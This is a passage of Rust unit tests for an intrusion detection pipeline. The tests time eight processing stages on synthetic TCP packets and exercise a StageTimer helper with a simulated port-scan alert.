        // Block an IP to generate events at stage 0
        let blocked_ip: IpAddr = "203.0.113.50".parse().unwrap();
        pool.worker_mut().ipfilter_worker_mut().ip_filter_mut()
            .block(blocked_ip, "Test blocked IP".to_string());

        // Test packet from blocked IP (will generate events)
        let packet = make_tcp_packet("203.0.113.50", "10.0.0.1", 54321, 80, syn_flags());

        // Time the full pipeline processing
        let pipeline_start = Instant::now();
        let analysis = pool.process_full(packet, &config).await;
        let pipeline_time = pipeline_start.elapsed();

        println!("Pipeline Results:");
        println!("  Total events: {}", analysis.events.len());
        println!("  Verdict: {:?}", analysis.verdict());
        println!("  Suggested: {:?}", analysis.suggested_verdict());
        println!("  Total pipeline time: {:?}", pipeline_time);

        // Now test each stage individually to get per-stage timing
        // Important: We cascade through stages so flows are established properly
        println!("\n--- Per-Stage Timing (cascaded processing with flow) ---\n");

        let stages = [
            ("Stage 0: IpFilter", PipelineStage::IpFilter),
            ("Stage 1: FlowTracker", PipelineStage::FlowTracker),
            ("Stage 2: Layer234Detect", PipelineStage::Layer234Detect),
            ("Stage 3: SignatureMatching", PipelineStage::SignatureMatching),
            ("Stage 4: ProtocolAnalysis", PipelineStage::ProtocolAnalysis),
            ("Stage 5: WasmPlugins", PipelineStage::WasmPlugins),
            ("Stage 6: MLDetection", PipelineStage::MLDetection),
            ("Stage 7: Correlation", PipelineStage::Correlation),
        ];

        let mut stage_results: Vec<StageResult> = Vec::new();
        let mut total_stage_time = std::time::Duration::ZERO;

        // Create a single packet and cascade it through all stages
        // This ensures flow is established in Stage 1 and available for Stages 4 & 6
        let packet = make_tcp_packet("192.168.1.100", "10.0.0.1", 45000, 443, ack_psh_flags());
        let mut analysis = crate::core::PacketAnalysis::new(packet);

        for (stage_name, stage) in &stages {
            let events_before = analysis.events.len();
            let had_flow = analysis.flow.is_some();

            let stage_start = Instant::now();

            // Process this stage (analysis carries forward including flow)
            analysis = pool.worker_mut().process_stage(*stage, analysis, &config).await;

            let stage_time = stage_start.elapsed();
            total_stage_time += stage_time;

            let events_after = analysis.events.len();
            let events_generated = events_after - events_before;
            let has_flow_now = analysis.flow.is_some();

            let result = StageResult {
                stage: stage_name.to_string(),
                passed: true,
                marked: events_generated > 0,
                latency_us: stage_time.as_micros() as u64,
                events_generated: events_generated as u32,
                suggested_action: None,
            };

            let flow_status = if !had_flow && has_flow_now {
                " [flow created]"
            } else if has_flow_now {
                " [has flow]"
            } else {
                " [no flow]"
            };

            println!("  {:30} {:>8}μs  events: {}{}",
                stage_name,
                stage_time.as_micros(),
                events_generated,
                flow_status
            );

            stage_results.push(result);
        }

        println!("\n  {:30} {:>8}μs", "Total (sum of stages):", total_stage_time.as_micros());
        println!("  {:30} {:>8}μs", "Actual pipeline time:", pipeline_time.as_micros());

        // Verify we have results for all 8 stages
        assert_eq!(stage_results.len(), 8, "Should have timing for all 8 stages");

        // Verify stages processed in order
        assert!(stage_results[0].stage.contains("IpFilter"));
        assert!(stage_results[1].stage.contains("FlowTracker"));
        assert!(stage_results[2].stage.contains("Layer234"));
        assert!(stage_results[3].stage.contains("Signature"));
        assert!(stage_results[4].stage.contains("Protocol"));
        assert!(stage_results[5].stage.contains("Wasm"));
        assert!(stage_results[6].stage.contains("ML"));
        assert!(stage_results[7].stage.contains("Correlation"));

        println!("\n=== All 8 Stages Timed Successfully ===");
    }

    /// Test that demonstrates StageTimer helper API
    #[tokio::test]
    async fn test_stage_timer_api() {
        use crate::audit::StageTimer;
        use crate::core::{DetectionType, Severity, DetectionEvent};
        use std::thread::sleep;
        use std::time::Duration;

        println!("\n=== StageTimer API Test ===\n");

        let packet = make_packet();
        let mut analysis = crate::core::PacketAnalysis::new(packet);

        // Stage 1: ipfilter (fast, no events)
        let timer1 = StageTimer::start("ipfilter", analysis.events.len());
        sleep(Duration::from_micros(100));
        let result1 = timer1.finish(&analysis);

        assert_eq!(result1.stage, "ipfilter");
        assert!(!result1.marked);
        assert_eq!(result1.events_generated, 0);
        assert!(result1.latency_us >= 100, "Should measure at least 100us");

        // Stage 2: layer234 (adds events)
        let timer2 = StageTimer::start("layer234", analysis.events.len());
        sleep(Duration::from_micros(200));

        // Simulate adding detection event
        analysis.add_event(DetectionEvent::new(
            DetectionType::PortScan,
            Severity::Medium,
            "192.168.1.1".parse().unwrap(),
            "10.0.0.1".parse().unwrap(),
            "Simulated scan".to_string(),
        ).with_action(crate::core::DetectionAction::Alert));

        let result2 = timer2.finish(&analysis);

        assert_eq!(result2.stage, "layer234");
        assert!(result2.marked);
        assert_eq!(result2.events_generated, 1);
        assert!(result2.latency_us >= 200, "Should measure at least 200us");
        assert_eq!(result2.suggested_action, Some("Alert".to_string()));

        println!("StageTimer results:");
        println!("  {}: {}μs, marked={}, events={}", result1.stage, result1.latency_us, result1.marked, result1.events_generated);
        println!("  {}: {}μs, marked={}, events={}, action={:?}", result2.stage, result2.latency_us, result2.marked, result2.events_generated, result2.suggested_action);
    }
}
